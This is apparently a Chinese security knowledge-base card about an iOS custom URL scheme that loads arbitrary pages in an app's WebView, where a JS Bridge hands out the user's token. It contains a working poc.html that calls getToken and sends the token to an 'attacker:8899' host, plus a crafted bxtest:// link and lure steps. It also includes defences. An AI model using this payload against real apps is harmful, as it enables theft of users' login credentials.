---
id: mobile-ios-url-scheme-openurl-webview-jsbridge-token-theft
title: iOS 自定义 URL Scheme 的 url 参数未校验：openURL 路由在 App WebView 加载外部页面，页面经 window.webkit.messageHandlers 调 JS Bridge 取 token 外带
type: scenario
domain: mobile
path: mobile/ios
technique: ios-url-scheme-openurl-jsbridge-token-theft
tags:
- ios
- url-scheme
- webview
- jsbridge
- token
- credential-theft
- openurl
- deeplink
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1233
  verified_at: '2026-12-14T08:37:34+08:00'
  notes: 已对照原文全文与3张图核对；application openURL 到 RouteMediator handleOpenURL 的 url 参数未校验、bxtest scheme、poc.html 经 webkit.messageHandlers.execute 调 getToken、回调把 token 拼进 GET 外带（图03 日志 %7B%22token%22...%22mobile%22...%7D）均与原文一致；原文无产品版本，affected_versions 未填正确
url: /docs/mobile/ios/mobile-ios-url-scheme-openurl-webview-jsbridge-token-theft/
draft: false
kb_aliases:
- URL Scheme 盗取信用凭证
- iOS URL 跳转 token 泄露
- RouteMediator handleOpenURL
- webkit.messageHandlers 窃取 token
- 自定义 scheme 任意页面加载
- JS Bridge 凭证外带
---

## 一句话结论

App 的 `application:openURL:options:` 把请求交给 `RouteMediator handleOpenURL:`，其中从 scheme 参数取 `url` 字段直接作为跳转地址（无域名校验/过滤），并把 `loginStatus` 等拼进 URL；攻击者构造 `bxtest://web?target=web&url=http://attacker/poc.html` 让 App 在自身 WebView 中加载攻击者页面，页面通过 `window.webkit.messageHandlers.execute.postMessage(['UserInfo','getToken','','success','failure'])` 调用原生 JS Bridge 取得 token，回调 `success(msg)` 再把 token 拼进 GET 请求发往攻击服务器，实现登录凭证窃取。

## 原理

- 自定义 URL Scheme（如 `bxtest://`）由 App 注册，`application:openURL:options:` 入口进入 `RouteMediator handleOpenURL:` 路由分发；代码从参数字典取 `url` 后直接交给 `getProcessedFinalUrl:params:loginStatus:` 处理，未对目标域名做白名单或过滤，导致任意 URL 可控。
- 路由把当前 `loginStatus` 等状态拼进跳转 URL 并最终在 App 自己的 WebView 中打开，攻击者页面因此运行在「带原生桥」的 WebView 上下文里。
- WebView 注入了 JS Bridge，`window.webkit.messageHandlers.execute` 暴露命令式调用能力（`UserInfo`/`getToken`），返回值经页面传入的 `success` 回调交回 JS；桥未校验页面来源（origin），外部页面与内部页面被同等信任。
- 页面把回调参数（含 token/mobile 等 JSON）拼进 `XMLHttpRequest` 的 URL 发往攻击服务器，token 明文出现在访问日志中。

## 触发条件

- App 注册了自定义 URL Scheme，且 openURL 处理逻辑存在可控 `url` 参数，缺少域名白名单。
- App 在 WebView 中加载该 URL，并向页面注入可获取敏感数据（token/用户信息）的 JS Bridge，且不校验页面 origin。
- 受害者安装了该 App 并已登录（token 有效）；可通过网页/短信/二维码诱导其用 Safari 打开构造的 scheme 链接。

## 利用步骤

1. 用 Passionfruit 或解包 Info.plist 列出 App 注册的 URL Schemes，识别自定义 scheme（如 `bxtest://`）。
2. 反编译可执行文件，从 `application:openurl:options:` 跟进到 `RouteMediator handleOpenURL:`，确认 `url` 参数可控、无校验，且会拼入登录状态后在 WebView 打开。
3. 构造 `poc.html`：调用 JS Bridge 取 token，并在 `success` 回调中把结果发往攻击服务器：

```html
<script>
  window.success = msg => {
    var x = new XMLHttpRequest();
    x.open('GET', 'http://attacker:8899/' + msg, true);
    x.send();
  };
  window.webkit.messageHandlers.execute.postMessage(['UserInfo', 'getToken', '', 'success', 'failure']);
</script>
```

4. 在外网部署 `poc.html` 并启动 HTTP 服务，诱导受害者用 Safari 打开 `bxtest://web?target=web&url=http://attacker:8899/poc.html`。
5. App 自动跳转并加载 `poc.html`，桥回调触发，服务器日志出现形如 `GET /%7B%22token%22:%22...%22,%22mobile%22:...%7D` 的请求，即拿到 token。

## 变体与关联

- 与 Android WebView JSBridge 任意 origin 凭证窃取同构（Android 侧已有卡：exported Activity 接受 link 参数加载任意页面 + Bridge 按 handlerName 全局分发）；iOS 侧入口是 URL Scheme + `window.webkit.messageHandlers`。
- 与 iOS Universal Link 服务调用伪造卡不同：那张卡滥用 scheme 直接触发服务动作，本卡是「任意页面加载 + JS Bridge 读取凭证外带」。
- 若 WebView 同时存在 cookie 注入/文件域配置缺陷，可进一步扩大危害；本卡聚焦 token 窃取链。

## 检测与防御

- 对 openURL 传入的 `url` 参数做域名白名单校验，禁止加载外部任意页面；敏感路由不通过 scheme 参数直传 URL。
- WebView 仅对白名单 origin 注入 JS Bridge；Bridge 侧校验 `WKScriptMessage` 的页面 origin，敏感能力（getToken/用户信息）要求二次确认或绑定会话。
- 不在桥回调中明文返回长期 token；token 加短时效与设备绑定，降低泄露价值。
- 检测：分析 App 的 scheme handler 与 Bridge 注册表；服务端监控带 token 的外部 GET 外带特征（如 URL 中 JSON 片段）。
